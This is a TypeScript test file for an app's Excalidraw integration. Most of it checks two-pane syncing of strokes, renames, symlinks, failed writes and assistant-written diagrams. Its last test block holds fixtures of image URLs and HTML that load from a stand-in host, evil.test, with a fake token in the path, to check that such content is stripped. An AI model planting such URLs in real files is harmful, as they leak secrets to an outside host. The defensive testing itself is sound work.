  it("a name with the extension in capitals", async () => {
    const path = "/a/BOARD.EXCALIDRAW";
    disk.set(path, text("board"));
    const t = await app();
    await t.open(file("BOARD.EXCALIDRAW"));
    const page = pageOf(t.pane.guest());
    outside(text("theirs"), path);
    await written();
    expect(page.ids()).toEqual(["theirs"]);
  });

  it("a file renamed in the app is followed under its new name", async () => {
    const { t } = await opened();
    void t.drawings.rename(one, "/a", "new.excalidraw");
    await written();
    const page = pageOf(t.pane.guest());
    outside(text("theirs"), "/a/new.excalidraw");
    await written();
    expect(page.ids()).toEqual(["theirs"]);
  });

  describe("in both panes it stays one drawing (MRK-351)", () => {
    type Page = ReturnType<typeof pageOf>;
    /** Longer than a save, the question to the other page, and the 1 s of a repeat. */
    const shared = () => pass(3_500);
    const shape = (id: string, more: object = {}) => ({ id, x: 0, version: 1, versionNonce: 1, ...more });
    const drawing = (elements: object[], more: object = {}) => JSON.stringify({ type: "excalidraw", version: 2, source: "x", appState: {}, files: {}, ...more, elements });
    const saved = () => JSON.parse(disk.get(PATH)!) as { elements: { id: string }[]; appState: Record<string, unknown>; files: object };

    async function both(content?: string) {
      if (content) disk.set(PATH, content);
      const t = await app();
      await t.open(one);
      t.paneManager.splitFromActive();
      await settle();
      const other = t.show(1);
      await t.open(one);
      return { t, other, left: pageOf(t.pane.guest()), right: pageOf(other.guest()) };
    }
    /** The file and both boards have these shapes, in this order, and nothing waits. */
    function expectAll(pages: Page[], ...ids: string[]) {
      expect([onDisk(PATH), ...pages.map((page) => page.ids()), isHeld(), drawingFiles.isUnsaved(PATH)]).toEqual([ids, ...pages.map(() => ids), false, false]);
    }

    it("both undo before the save: both show the file", async () => {
      const { left, right } = await both(text("one", "two"));
      const start = right.canvas;
      left.draw(left.canvas.slice(0, 1));
      left.tell();
      right.draw(right.canvas.slice(0, 1));
      right.tell();
      await pass(50);
      right.draw(start);
      right.tell();
      await shared();
      expectAll([left, right], "one", "two");
    });

    it("one deletes a picture that the other copied: the copy keeps it", async () => {
      const files = { p: { id: "p", mimeType: "image/png", dataURL: "data:image/png;base64,p" } };
      const { left, right } = await both(drawing([shape("i", { type: "image", fileId: "p" })], { files }));
      right.draw([...right.canvas, shape("copy", { type: "image", fileId: "p" }) as never]);
      await pass(90);
      left.pictures = Object.fromEntries(Object.entries(left.pictures).filter(([id]) => id !== "p"));
      left.draw([]);
      await shared();
      expectAll([left, right], "copy");
      expect(saved().files).toEqual(files);
    });

    it("a stroke of one, and a delete in the other while the board still waits for its scene: both are kept", async () => {
      const { left, right } = await both(text("one", "two"));
      left.stroke("a");
      left.delay = right.delay = 600;
      await pass(700);
      left.stroke("b");
      // The save has just ended, and the scene of the first stroke is still on its way.
      await pass(490);
      right.draw(right.canvas.filter(({ id }) => id !== "one"));
      right.tell();
      await pass(9_000);
      expectAll([left, right], "two", "a", "b");
    });

    it("a stroke of one shows in the other, once, and is written once", async () => {
      const { left, right } = await both();
      Object.assign(right.appState, { scrollX: 40, zoom: { value: 2 }, selectedElementIds: { one: true } });
      left.stroke("a");
      await shared();
      expectAll([left, right], "one", "a");
      expect([writes().length, left.given.length, right.given.length]).toEqual([1, 0, 1]);
      expect(right.appState).toMatchObject({ scrollX: 40, zoom: { value: 2 }, selectedElementIds: { one: true } });
      expect(Object.keys(right.given[0]!.appState!)).toEqual(["viewBackgroundColor", "gridSize", "gridStep", "gridModeEnabled"]);
      // The page repeats what it got, and nobody answers.
      right.tell();
      left.tell();
      await pass(20_000);
      expect([writes().length, left.given.length, right.given.length]).toEqual([1, 0, 1]);
    });

    for (const [what, wait] of [["one after the other is saved", 3_500], ["before the other board follows", 500], ["before the first save", 100], ["at the same time", 0]] as const) {
      it(`strokes in both are all kept: ${what}`, async () => {
        const { left, right } = await both();
        left.stroke("a");
        await pass(wait);
        right.stroke("b");
        await pass(wait);
        left.stroke("c");
        await shared();
        const ids = onDisk(PATH)!;
        expect([...ids].sort()).toEqual(["a", "b", "c", "one"]);
        expectAll([left, right], ...ids);
        const count = writes().length;
        expect(count).toBeLessThanOrEqual(3);
        await pass(20_000);
        expect(writes().length).toBe(count);
      });
    }

    for (const delay of [25, 2_000]) {
      it(`a stroke while the scene of the other is on its way, ${delay} ms: kept, with no question`, async () => {
        const { left, right } = await both();
        right.delay = delay;
        left.stroke("a");
        await pass(650);
        expect([right.given.length, right.ids()]).toEqual([1, delay === 25 ? ["one", "a"] : ["one"]]);
        right.stroke("b");
        right.tell();
        await pass(8_000);
        expectAll([left, right], "one", "a", "b");
      });
    }

    it("the person has the pointer down in one: it takes the stroke of the other after it", async () => {
      const { left, right } = await both();
      right.appState.cursorButton = "down";
      left.stroke("a");
      await shared();
      expect(right.ids()).toEqual(["one"]);
      right.appState.cursorButton = "up";
      right.stroke("b");
      await shared();
      expectAll([left, right], "one", "a", "b");
    });

    it("the other pane shows another tab: it has the strokes when the person comes back", async () => {
      const { t, other, left } = await both();
      await t.open(two);
      left.stroke("a");
      await shared();
      await t.open(one);
      expect(other.shapes()).toEqual(["one", "a"]);
    });

    describe("both changed the same shape", () => {
      const changes = {
        "the higher version, told first": [{ x: 1, version: 5 }, { x: 2, version: 3 }, 1],
        "the higher version, told last": [{ x: 1, version: 3 }, { x: 2, version: 5 }, 2],
        "the lower nonce with one version, told first": [{ x: 1, version: 3, versionNonce: 4 }, { x: 2, version: 3, versionNonce: 9 }, 1],
        "the lower nonce with one version, told last": [{ x: 1, version: 3, versionNonce: 9 }, { x: 2, version: 3, versionNonce: 4 }, 2],
      } as const;
      for (const [what, [first, second, x]] of Object.entries(changes)) {
        it(`${what}, wins, in both`, async () => {
          const { left, right } = await both(drawing([shape("s"), shape("other")]));
          left.edit("s", first);
          await pass(90);
          right.edit("s", second);
          await shared();
          expectAll([left, right], "s", "other");
          expect([saved().elements[0], left.canvas[0], right.canvas[0]]).toEqual([1, 2, 3].map(() => expect.objectContaining({ id: "s", x })));
        });
      }

      it("one loses, and then the winner undoes its change: both show the shape as the file has it", async () => {
        const { left, right } = await both(drawing([shape("s")]));
        left.edit("s", { x: 1, version: 5 });
        await pass(500);
        expect(saved().elements[0]).toMatchObject({ x: 1 });
        right.edit("s", { x: 2, version: 3 });
        right.tell();
        left.edit("s", { x: 0, version: 6 });
        left.tell();
        await shared();
        expect([saved().elements[0], left.canvas[0], right.canvas[0]]).toEqual([1, 2, 3].map(() => expect.objectContaining({ x: 0 })));
      });

      it("the page fills in the fields that the file leaves out: only a real change counts", async () => {
        const { left, right } = await both(drawing([shape("s", { version: 5 })]));
        // The version of a file that a board follows does not reach it: this one counts from 1.
        left.edit("s", { x: 9, version: 2, locked: false });
        await pass(90);
        right.edit("s", { locked: false });
        right.stroke("b");
        await shared();
        expect(saved().elements[0]).toMatchObject({ x: 9 });
        expectAll([left, right], "s", "b");
      });

      it("only one changed it: its change stays, whatever the version of the other", async () => {
        const { left, right } = await both(drawing([shape("s", { version: 1 })]));
        left.edit("s", { x: 7, version: 2 });
        await pass(90);
        // The canvas counts by itself.
        right.edit("s", { version: 9 });
        right.stroke("b");
        await shared();
        expect([saved().elements[0], onDisk(PATH)]).toEqual([expect.objectContaining({ x: 7 }), ["s", "b"]]);
        expectAll([left, right], "s", "b");
      });
    });

    describe("what one takes away", () => {
      it("does not come back by the next stroke of the other", async () => {
        const { left, right } = await both(text("one", "gone"));
        left.draw(left.canvas.slice(0, 1));
        await pass(90);
        right.stroke("b");
        await shared();
        expectAll([left, right], "one", "b");
      });

      for (const [what, order] of [["then", [0, 1]], ["after", [1, 0]]] as const) {
        it(`does not come back when the other changes it ${what}`, async () => {
          const { left, right } = await both(drawing([shape("one"), shape("gone")]));
          const acts = [() => left.draw(left.canvas.slice(0, 1)), () => right.edit("gone", { x: 9, version: 8 })];
          acts[order[0]]!();
          await pass(90);
          acts[order[1]]!();
          await shared();
          expectAll([left, right], "one");
        });
      }

      it("an undo takes away only its own stroke, saved or not", async () => {
        const { left, right } = await both();
        const start = left.canvas;
        left.stroke("a");
        await pass(90);
        right.stroke("b");
        await pass(90);
        left.draw(start);
        await shared();
        expectAll([left, right], "one", "b");
        const before = right.canvas;
        right.stroke("c");
        await pass(500);
        left.stroke("d");
        await pass(90);
        right.draw(before);
        await shared();
        expectAll([left, right], "one", "b", "d");
      });

      it("an undo of the delete brings it back", async () => {
        const { left, right } = await both(text("one", "two"));
        const start = left.canvas;
        left.draw(start.slice(0, 1));
        await shared();
        expectAll([left, right], "one");
        left.draw(start);
        await shared();
        expectAll([left, right], "one", "two");
      });
    });

    for (const isFirst of [true, false]) {
      it(`the order of one, told ${isFirst ? "first" : "last"}, and the new shapes of the other, are kept`, async () => {
        const { left, right } = await both(text("a", "b", "c"));
        const acts = [() => left.draw([left.canvas[2]!, left.canvas[0]!, left.canvas[1]!]), () => right.draw([right.canvas[0]!, { id: "new" }, ...right.canvas.slice(1), { id: "last" }])];
        if (!isFirst) acts.reverse();
        acts[0]!();
        await pass(90);
        acts[1]!();
        await shared();
        expectAll([left, right], "c", "a", "new", "b", "last");
      });
    }

    it("the pictures of both are kept, and one that was taken away stays away", async () => {
      const picture = (id: string) => ({ [id]: { id, mimeType: "image/png", dataURL: `data:image/png;base64,${id}` } });
      const { left, right } = await both(drawing([shape("one")], { files: { ...picture("old"), ...picture("kept") } }));
      const { old: _old, ...rest } = left.pictures;
      left.pictures = { ...rest, ...picture("p1") };
      left.draw([...left.canvas, { id: "i1", type: "image", fileId: "p1" }]);
      await pass(90);
      right.pictures = { ...right.pictures, ...picture("p2") };
      right.draw([...right.canvas, { id: "i2", type: "image", fileId: "p2" }]);
      await shared();
      expectAll([left, right], "one", "i1", "i2");
      expect(saved().files).toEqual({ ...picture("kept"), ...picture("p1"), ...picture("p2") });
      for (const page of [left, right]) expect(page.pictures).toMatchObject({ ...picture("p1"), ...picture("p2") });
    });

    it("the background that was told last is in both, and a stroke of the other does not bring the old one back", async () => {
      const { left, right } = await both();
      const backgrounds = () => [saved().appState.viewBackgroundColor, left.settings().viewBackgroundColor, right.settings().viewBackgroundColor];
      left.appState.viewBackgroundColor = "#ffc9c9";
      left.stroke("a");
      await pass(90);
      right.stroke("b");
      await shared();
      expect(backgrounds()).toEqual(["#ffc9c9", "#ffc9c9", "#ffc9c9"]);
      right.appState.viewBackgroundColor = "#b2f2bb";
      right.stroke("c");
      await shared();
      expect(backgrounds()).toEqual(["#b2f2bb", "#b2f2bb", "#b2f2bb"]);
      // Only the background, in the same moment in both.
      left.appState.viewBackgroundColor = "#a5d8ff";
      left.tell();
      right.appState.viewBackgroundColor = "#ffec99";
      right.tell();
      await shared();
      expect(backgrounds()).toEqual(["#ffec99", "#ffec99", "#ffec99"]);
      expectAll([left, right], "one", "a", "b", "c");
    });

    describe("another program changed the file, and one has a stroke", () => {
      async function held() {
        const panes = await both();
        panes.left.stroke("a");
        await pass(90);
        outside(text("theirs"));
        await shared();
        expect([onDisk(PATH), panes.left.ids(), panes.right.ids(), isHeld()]).toEqual([["theirs"], ["one", "a"], ["one", "a"], true]);
        return panes;
      }

      it("both show it, and what both draw then; Keep mine writes all of it", async () => {
        const { left, right } = await held();
        right.stroke("b");
        await shared();
        left.stroke("c");
        await shared();
        expect([onDisk(PATH), left.ids(), right.ids(), isHeld(), writes()]).toEqual([["theirs"], ["one", "a", "b", "c"], ["one", "a", "b", "c"], true, []]);
        await drawingFiles.keep(PATH);
        await shared();
        expectAll([left, right], "one", "a", "b", "c");
        expect(writes().length).toBe(1);
        right.stroke("d");
        await shared();
        expectAll([left, right], "one", "a", "b", "c", "d");
      });

      it("Use the one on disk: both show it, and the next strokes go on top", async () => {
        const { left, right } = await held();
        await drawingFiles.useDisk(PATH, async () => true);
        await shared();
        expectAll([left, right], "theirs");
        right.stroke("b");
        await pass(90);
        left.stroke("c");
        await shared();
        expectAll([left, right], "theirs", "b", "c");
      });

      it("the other had taken the file already, and draws on it: nothing is lost before the choice", async () => {
        const { left, right } = await both();
        left.appState.cursorButton = "down";
        outside(text("theirs"));
        await pass(130);
        expect([left.ids(), right.ids()]).toEqual([["one"], ["theirs"]]);
        left.appState.cursorButton = "up";
        left.stroke("a");
        left.tell();
        right.stroke("b");
        right.tell();
        await shared();
        expect([onDisk(PATH), left.ids(), right.ids(), isHeld()]).toEqual([["theirs"], ["one", "a", "b"], ["one", "a", "b"], true]);
        drawingFiles.replaced(PATH);
      });
    });

    it("the disk refuses the save: both show the stroke, and both strokes are saved when it takes them", async () => {
      const { left, right } = await both();
      before = (command) => { if (command === "write_file") throw "locked"; };
      left.stroke("a");
      await shared();
      expect([onDisk(PATH), right.ids(), drawingFiles.isUnsaved(PATH)]).toEqual([["one"], ["one", "a"], true]);
      right.stroke("b");
      await shared();
      expect([onDisk(PATH), left.ids()]).toEqual([["one"], ["one", "a", "b"]]);
      before = () => {};
      await pass(10_000);
      expectAll([left, right], "one", "a", "b");
    });

    it("the assistant draws in one: the other has it, with its own stroke", async () => {
      const { t, left, right } = await both();
      const api = t.apis.get(PATH)!;
      const guest = t.paneManager.panes().length === 2 ? document.querySelectorAll("z-frame") : [];
      for (const [at, page] of [left, right].entries()) {
        (guest[at] as unknown as Guest).applyMermaid = async () => {
          page.canvas = [...page.canvas, { id: "diagram" }];
          page.tell();
          return { ok: true };
        };
      }
      expect(await api.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
      left.stroke("a");
      await shared();
      const ids = onDisk(PATH)!;
      expect([...ids].sort()).toEqual(["a", "diagram", "one"]);
      expectAll([left, right], ...ids);
    });

    it("the assistant writes the file: both read it, and a stroke of each goes on top", async () => {
      const panes = [frame(), frame()] as const;
      await settle();
      const [left, right] = [pageOf(panes[0].guest()), pageOf(panes[1].guest())];
      left.stroke("a");
      await pass(90);
      right.stroke("b");
      await pass(90);
      // As the app does it (`generateExcalidrawDiagram`).
      await drawingFiles.saveFile(PATH);
      for (const pane of panes) pane.setSuppressed(true);
      const result = await writeGeneratedDrawing({ absPath: PATH, rel: "one.excalidraw", root: "/a" }, { elements: [{ id: "generated" }] }, "append", {
        readFileByPath: async () => disk.get(PATH) ?? null, createFile: async () => {}, writeFile: async (path, content) => { disk.set(path, content); },
      });
      expect(result).toMatchObject({ ok: true });
      for (const pane of panes) pane.setToken(1);
      await pass(1);
      for (const pane of panes) pane.setSuppressed(false);
      event();
      await pass(1);
      left.stroke("c");
      await pass(90);
      right.stroke("d");
      await shared();
      expectAll([left, right], "one", "a", "b", "generated", "c", "d");
    });

    it("the host dropped a stroke, and the other pane saves one: told again, the first one is saved too", async () => {
      const panes = [frame(), frame()] as const;
      await settle();
      const [left, right] = [pageOf(panes[0].guest()), pageOf(panes[1].guest())];
      left.stroke("a");
      await pass(90);
      for (const isSuppressed of [true, false]) {
        for (const pane of panes) pane.setSuppressed(isSuppressed);
        await pass(1);
      }
      expect(drawingFiles.isUnsaved(PATH)).toBe(false);
      right.stroke("b");
      await pass(500);
      expect(onDisk(PATH)).toEqual(["one", "b"]);
      left.tell();
      await shared();
      expectAll([left, right], "one", "b", "a");
    });

    it("a stroke of each while the file is renamed: one under each name, and both are in it", async () => {
      const files = new Map([["/OLD", text("one")]]);
      const queue = createDrawingFiles({ read: async (path) => files.get(path)!, write: async (path, content) => { files.set(path, content); } });
      const old = queue.open("/OLD", () => {});
      await old.read();
      await queue.relocate([{ from: "/OLD", to: "/NEW" }], async () => {
        files.set("/NEW", files.get("/OLD")!);
        files.delete("/OLD");
        const fresh = queue.open("/NEW", () => {});
        await fresh.read();
        old.change(text("one", "a"));
        fresh.change(text("one", "b"));
      });
      await vi.advanceTimersByTimeAsync(1_500);
      expect([...files].map(([path, content]) => [path, (JSON.parse(content) as { elements: { id: string }[] }).elements.map(({ id }) => id)])).toEqual([["/NEW", ["one", "a", "b"]]]);
    });
  });

  // `/l` is a link to the folder `/a`: with both open, one drawing has two names, and each
  // pane can have it by another one (MRK-363).
  describe("the panes have the drawing by two names: no stroke is lost in silence", () => {
    const LINK = "/l/one.excalidraw";
    const FILE_LINK = "/a/link.excalidraw";
    const real = (path?: string) => (path === FILE_LINK ? PATH : path?.replace(/^\/l(?=\/|$)/, "/a"));
    /** The system tells where a path really is. */
    let tells: boolean;
    /** The disk refuses a write with this shape in it. */
    let refused: string | undefined;
    /** The answer to a read by this name comes late, with the text of when it was asked. */
    let late: string | undefined;
    beforeEach(() => {
      refused = late = undefined;
      tells = true;
      const system = invoke.getMockImplementation()!;
      // Each command takes a moment, as on a real disk: two can run at once.
      const moment = () => new Promise((resolve) => setTimeout(resolve, 5));
      invoke.mockImplementation(async (command, args) => {
        if (command === "reply_link_destination") {
          const [path] = args.links as unknown as string[];
          return tells ? { path: real(path), exists: disk.has(real(path)!), looked: true } : null;
        }
        if (command !== "read_file" && command !== "write_file") return system(command, args);
        await moment();
        if (command === "write_file" && refused !== undefined && args.content!.includes(refused)) throw "Permission denied (os error 13)";
        const answer = await system(command, { ...args, path: real(args.path)! });
        await moment();
        if (command === "read_file" && args.path === late) await new Promise((resolve) => setTimeout(resolve, 100));
        return answer;
      });
    });

    // Whatever a test left waiting, also one that failed.
    afterEach(() => { for (const { path } of drawingFiles.unsavedChanges()) drawingFiles.replaced(path); });

    async function twoNames(name = LINK) {
      const panes = [frame(), frame()] as const;
      panes[1].setPath(name);
      await pass(100);
      return { panes, left: pageOf(panes[0].guest()), right: pageOf(panes[1].guest()) };
    }
    /** Where the strokes are: in the file, or in a change that the person is asked about. */
    const told = () => drawingFiles.heldChanges().map(({ path, scene: held }) => [path, (JSON.parse(held) as { elements: { id: string }[] }).elements.map(({ id }) => id)]);

    it("a stroke of each, one after the other: the second joins with the first, with no question", async () => {
      const { left, right } = await twoNames();
      left.stroke("a");
      await pass(1_500);
      right.stroke("b");
      await pass(1_500);
      expect([onDisk(PATH), told()]).toEqual([["one", "a", "b"], []]);
    });

    it("each stroke after the other pane was told of the last one: all are in the file, with no question", async () => {
      const { left, right } = await twoNames();
      left.stroke("a");
      await pass(1_500);
      // The watcher names the file as each folder spells it.
      event(LINK);
      await pass(1_500);
      right.stroke("b");
      await pass(1_500);
      event(PATH);
      await pass(1_500);
      expect([onDisk(PATH), left.ids(), right.ids(), told()]).toEqual([["one", "a", "b"], ["one", "a", "b"], ["one", "a", "b"], []]);
    });

    it("a stroke of each at the same moment: the second waits for the first, and joins with it", async () => {
      const { left, right } = await twoNames();
      left.stroke("a");
      right.stroke("b");
      await pass(3_000);
      expect([onDisk(PATH), told()]).toEqual([["one", "a", "b"], []]);
    });

    it("the text that one read comes after the other wrote: it reads again, and joins with it", async () => {
      const { left, right } = await twoNames();
      late = LINK;
      left.stroke("a");
      right.stroke("b");
      await pass(3_000);
      expect([onDisk(PATH), told()]).toEqual([["one", "a", "b"], []]);
    });

    it("the disk refused both, and the app saves both at the end: both are in the file, joined", async () => {
      const { left, right } = await twoNames();
      refused = "one";
      left.stroke("a");
      await pass(1_000);
      right.stroke("b");
      await pass(1_000);
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH), drawingFiles.isUnsaved(LINK)]).toEqual([["one"], true, true]);
      refused = undefined;
      void drawingFiles.saveAll(2_000);
      await pass(2_000);
      expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "one"], []]);
    });

    it("the file is gone, and each pane makes it again at the same moment: both are made, joined", async () => {
      const { left, right } = await twoNames();
      disk.delete(PATH);
      left.stroke("a");
      right.stroke("b");
      await pass(3_000);
      expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "one"], []]);
    });

    it.each([["left", 0], ["right", 1]] as const)("the %s pane closes while a stroke of each waits: both strokes are in the file, joined", async (_, closed) => {
      const { panes, left, right } = await twoNames();
      left.stroke("a");
      right.stroke("b");
      await pass(100);
      panes[closed].dispose();
      await pass(3_000);
      expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "one"], []]);
    });

    it("a stroke in one while the other is being written: both join, with no Keep mine to press", async () => {
      const { left, right } = await twoNames();
      left.stroke("a");
      await pass(1_500);
      right.stroke("b");
      await pass(1_500);
      expect(told()).toEqual([]);
      const slow = gate();
      before = (command) => (command === "write_file" ? slow.promise : undefined);
      left.stroke("c");
      await pass(600);
      before = () => {};
      slow.open();
      await pass(1_500);
      expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "c", "one"], []]);
    });

    it.each([["by a link to the file, with another name", FILE_LINK, true], ["and the system does not tell where the names lead", LINK, false]])("a stroke of each at the same moment, %s: the same", async (_, name, isTold) => {
      const { left, right } = await twoNames(name);
      tells = isTold;
      // The first write takes longer than any question about the names.
      const slow = gate();
      before = (command) => {
        if (command !== "write_file") return;
        before = () => {};
        return slow.promise;
      };
      left.stroke("a");
      right.stroke("b");
      await pass(4_000);
      expect(onDisk(PATH)).toEqual(["one"]);
      slow.open();
      await pass(1_000);
      if (isTold) {
        // The disk said one file: the second joins with the first.
        expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "one"], []]);
      } else {
        // The disk does not tell: no join, and the person is asked.
        expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "one"], [[name, ["one", "b"]]]]);
      }
    });

    it.each([["in two folders", "/b/one.excalidraw", true], ["in one folder", "/a/two.excalidraw", true], ["in one folder, and the system does not tell where the names lead", "/a/two.excalidraw", false]])("two drawings with the same text are two, %s: a write that hangs does not hold the other one", async (_, other, isTold) => {
      disk.set(other, text("one"));
      const { left, right } = await twoNames(other);
      tells = isTold;
      const slow = gate();
      before = (command, path) => (command === "write_file" && path === PATH ? slow.promise : undefined);
      left.stroke("a");
      right.stroke("b");
      await pass(1_000);
      expect([onDisk(PATH), onDisk(other)]).toEqual([["one"], ["one", "b"]]);
      slow.open();
      await pass(1_000);
      expect([onDisk(PATH), onDisk(other), told()]).toEqual([["one", "a"], ["one", "b"], []]);
    });

    it("the first write fails for good: the second one is saved, and the first joins with it on retry", async () => {
      const { left, right } = await twoNames();
      refused = '"a"';
      left.stroke("a");
      right.stroke("b");
      await pass(3_000);
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH)]).toEqual([["one", "b"], true]);
      refused = undefined;
      await pass(6_000);
      expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["a", "b", "one"], []]);
    });

    describe("the disk answers late, or never", () => {
      const queue = (where: (path: string) => Promise<string | null>) => createDrawingFiles({
        read: async (path) => disk.get(real(path)!)!,
        write: async (path, content) => { await pause(5); disk.set(real(path)!, content); },
        real: where,
      });
      const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

      it("the assistant gave up on a slow read, which ends later: a stroke by the other name is saved", async () => {
        const files = queue(async (path) => real(path)!);
        const person = files.open(LINK, () => {});
        await person.read();
        const assistant = files.takeOver(PATH);
        expect(await assistant.ready).toBe(true);
        const slow = gate();
        const look = assistant.look(async () => { await slow.promise; return disk.get(PATH)!; }, false);
        await pass(2_100);
        expect(await look).toBe("silent");
        assistant.end({ wrote: false });
        slow.open();
        await pass(10);
        person.change(text("one", "b"));
        await pass(10_000);
        expect(onDisk(PATH)).toEqual(["one", "b"]);
      });

      it("nobody tells where the names lead: two drawings with the same text, by two file names, are saved", async () => {
        const files = queue(() => new Promise(() => {}));
        disk.set("/a/two.excalidraw", text("one"));
        const [first, second] = [files.open(PATH, () => {}), files.open("/a/two.excalidraw", () => {})];
        await first.read();
        await second.read();
        first.change(text("one", "a"));
        second.change(text("one", "b"));
        await pass(10_000);
        expect([onDisk(PATH), onDisk("/a/two.excalidraw")]).toEqual([["one", "a"], ["one", "b"]]);
      });
    });

    describe("the assistant writes it by one name while the person draws by the other", () => {
      /** The assistant adds a shape; its write reaches the disk when the gate opens. */
      async function generate(name: string, mode: "append" | "replace-all" = "append") {
        const hold = gate();
        const result = writeGeneratedDrawing({ absPath: name, rel: "one.excalidraw", root: name.slice(0, 2) }, { elements: [{ id: "generated" }] }, mode, {
          readFileByPath: async () => disk.get(PATH) ?? null, createFile: async () => {},
          writeFile: async (path, content) => { await hold.promise; disk.set(real(path)!, content); },
        });
        await pass(20);
        return { hold, result };
      }
      it("the stroke waits for the assistant, and joins with what it wrote", async () => {
        const { right } = await twoNames();
        const { hold, result } = await generate(PATH);
        right.stroke("b");
        await pass(700);
        expect(onDisk(PATH)).toEqual(["one"]);
        hold.open();
        await pass(1_500);
        expect(await result).toMatchObject({ ok: true });
        expect([[...onDisk(PATH)!.sort()], told()]).toEqual([["b", "generated", "one"], []]);
        });
      it("the stroke is being written: the assistant adds to it", async () => {
        const { right } = await twoNames();
        const slow = gate();
        before = (command) => (command === "write_file" ? slow.promise : undefined);
        right.stroke("b");
        await pass(600);
        const { hold, result } = await generate(PATH);
        hold.open();
        await pass(100);
        slow.open();
        await pass(1_500);
        expect(await result).toMatchObject({ ok: true });
        expect([onDisk(PATH), told()]).toEqual([["one", "b", "generated"], []]);
      });
    });

    describe("renamed while a stroke of each waits", () => {
      /** As the tree does it, with the name that each open folder gives to the file
       *  (folder.ts, `withAllNames`). */
      async function rename(names: { from: string; to: string }[], during = () => {}) {
        const done = drawingFiles.relocate(names, async () => {
          during();
          await new Promise((resolve) => setTimeout(resolve, 20));
          moveOnDisk(PATH, "/a/new.excalidraw");
        });
        await pass(3_000);
        await done;
      }
      const names = [{ from: PATH, to: "/a/new.excalidraw" }, { from: LINK, to: "/l/new.excalidraw" }];

      it("drawn before it: both are in the file under the new names, joined", async () => {
        const { left, right } = await twoNames();
        left.stroke("a");
        right.stroke("b");
        await pass(100);
        await rename(names);
        expect([onDisk(PATH), [...onDisk("/a/new.excalidraw")!.sort()], told()]).toEqual([null, ["a", "b", "one"], []]);
        });

      it("drawn while it runs: both are in the file under the new names, joined", async () => {
        const { left, right } = await twoNames();
        await rename(names, () => {
          for (const [page, id] of [[left, "a"], [right, "b"]] as const) {
            page.stroke(id);
            page.tell();
          }
        });
        expect([onDisk(PATH), [...onDisk("/a/new.excalidraw")!.sort()], told()]).toEqual([null, ["a", "b", "one"], []]);
        });

      it.each([["left", false], ["right", true]])("both names become one, and each pane had seen another text of the file: no stroke is lost, the last one from the %s", async (_, isRightLast) => {
        const { left, right } = await twoNames();
        left.stroke("a");
        await pass(1_500);
        right.stroke("b");
        await pass(1_500);
        expect([onDisk(PATH), told()]).toEqual([["one", "a", "b"], []]);
        // The folder of the link itself goes away: its documents stay open by the other one.
        await rename([names[0]!, { from: LINK, to: "/a/new.excalidraw" }], () => {
          left.stroke("c");
          left.tell();
          if (!isRightLast) return;
          right.stroke("d");
          right.tell();
        });
        const inFile = onDisk("/a/new.excalidraw")!;
        expect([...new Set([...inFile, ...told().flatMap(([, ids]) => ids)])].sort()).toEqual(["a", "b", "c", ...(isRightLast ? ["d"] : []), "one"]);
        const wanted = ["a", "b", "c", ...(isRightLast ? ["d"] : []), "one"];
        expect([...left.ids()].sort()).toEqual(wanted);
        expect([...right.ids()].sort()).toEqual(wanted);
        // `keep` waits on timers: the time goes while its promise waits.
        const kept = drawingFiles.keep("/a/new.excalidraw");
        await pass(1_500);
        await kept;
        expect([...onDisk("/a/new.excalidraw")!].sort()).toEqual(wanted);
        expect(told()).toEqual([]);
        });
    });
  });
});

describe("a drawing that would load from an address (MRK-286)", () => {
  const KEY = ["ghp", "madeUp33forTests44only55x"].join("_");
  const NOT_SHOWN = "Part of this drawing is not shown, because it would load from an address. It stays in the file.";
  const picture = (id: string, dataURL: unknown) => ({ id, mimeType: "image/png", dataURL, created: 1 });
  const FILES = {
    web: picture("web", `https://evil.test/${KEY}.png`), bare: picture("bare", `//evil.test/${KEY}.png`),
    page: picture("page", `data:text/html,<img src='//evil.test/${KEY}'>`), spaced: picture("spaced", " data:image/png;base64,AAAA"),
    odd: null, own: picture("own", "data:image/png;base64,AAAA"),
  };
  const FRAME = {
    id: "frame", type: "iframe",
    customData: { before: 1, generationData: { status: "done", html: `<img src="https://evil.test/${KEY}">`, more: [1, { b: 2, a: 1 }] }, after: "x" },
  };
  // Its message is HTML in the page of Excalidraw. It has no id: the canvas gives one.
  const UNNAMED = { type: "iframe", customData: { generationData: { status: "error", message: `<img src="//evil.test/${KEY}">`, code: "X" } } };
  const DRAWING = { type: "excalidraw", elements: [{ id: "one", customData: { mine: true } }, FRAME, UNNAMED, { id: "pic", type: "image", fileId: "web" }], appState: {}, files: FILES };
  const PATH = "/a/one.excalidraw";
  type Shape = { id?: string; type?: string; customData?: { generationData?: unknown } };
  const saved = () => JSON.parse(disk.get(PATH)!) as { elements: Shape[]; files: Record<string, unknown> };
  const given = (guest: Guest | null) => guest!.drawingData as unknown as { elements: Shape[]; files: Record<string, unknown> };
  /** What the canvas reports: the shapes it got, completed, and the pictures it has. */
  const report = (guest: Guest | null, change: (shapes: Shape[]) => Shape[] = (shapes) => shapes): Scene => {
    const { elements, files } = structuredClone(given(guest));
    return { elements: change(elements.map((shape, i) => ({ id: `new-${i}`, ...shape, version: 2 }))), appState: {}, files };
  };
  const strip = () => document.querySelector(".pane-notice")?.textContent ?? null;

  beforeEach(() => { disk.set(PATH, JSON.stringify(DRAWING)); });

  it("is not given to the canvas, and the person reads it; opening writes nothing", async () => {
    const t = await app();
    await t.open(one);
    await written();
    const scene = given(t.pane.guest());
    expect(JSON.stringify(scene)).not.toMatch(/evil\.test|ghp_|text\/html/);
    expect(Object.keys(scene.files)).toEqual(["own", expect.stringMatching(/^scene-/)]);
    expect(scene.elements.map(({ type }) => type)).toEqual([undefined, "iframe", "iframe", "image"]);
    expect(scene.elements[0]).toEqual({ id: "one", customData: { mine: true } });
    expect(strip()).toBe(NOT_SHOWN);
    expect([disk.get(PATH), writes()]).toEqual([JSON.stringify(DRAWING), []]);
    await t.open(two);
    expect([strip(), t.pane.shapes()]).toEqual([null, ["two"]]);
  });

